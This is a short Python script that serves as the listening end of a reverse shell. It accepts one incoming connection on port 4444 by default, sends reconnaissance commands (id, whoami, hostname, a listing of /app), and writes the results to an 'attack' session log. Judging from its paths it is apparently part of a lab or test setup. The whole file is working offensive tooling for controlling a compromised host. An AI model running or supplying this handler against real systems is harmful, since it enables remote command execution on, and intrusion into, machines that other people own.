#!/usr/bin/env python3
"""Tiny listener that accepts one reverse shell and logs a short session."""
import socket
import sys
import time
from datetime import datetime, timezone

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 4444
OUT = "/logs/attack/revshell_session.log"


def utc_now():
    return datetime.now(timezone.utc).isoformat(timespec="milliseconds").replace("+00:00", "Z")


def main():
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", PORT))
    srv.listen(5)
    srv.settimeout(20)
    print(f"[*] listening on 0.0.0.0:{PORT}", flush=True)
    try:
        conn, addr = srv.accept()
    except socket.timeout:
        print("[-] timeout: no reverse shell connected", flush=True)
        srv.close()
        sys.exit(1)
    print(f"[+] session from {addr[0]}:{addr[1]}", flush=True)

    commands = "id; whoami; hostname; cat /etc/hostname; ls -la /app; exit\n"
    conn.sendall(commands.encode())
    conn.settimeout(2.0)
    chunks = []
    deadline = time.time() + 6
    last_data = time.time()
    while time.time() < deadline:
        try:
            data = conn.recv(4096)
        except socket.timeout:
            if time.time() - last_data > 1.2:
                break
            continue
        if not data:
            break
        chunks.append(data)
        last_data = time.time()
    conn.close()
    srv.close()

    output = b"".join(chunks).decode("utf-8", "replace")
    entry = (
        f"===== {utc_now()} reverse shell from {addr[0]}:{addr[1]} =====\n"
        f"commands: {commands.strip()}\n"
        f"--- output ---\n{output}\n"
    )
    try:
        import os
        os.makedirs(os.path.dirname(OUT), exist_ok=True)
        with open(OUT, "a", encoding="utf-8") as fh:
            fh.write(entry)
    except OSError as exc:
        print(f"listener: cannot write session log: {exc}", file=sys.stderr, flush=True)
    print(entry, flush=True)


if __name__ == "__main__":
    main()
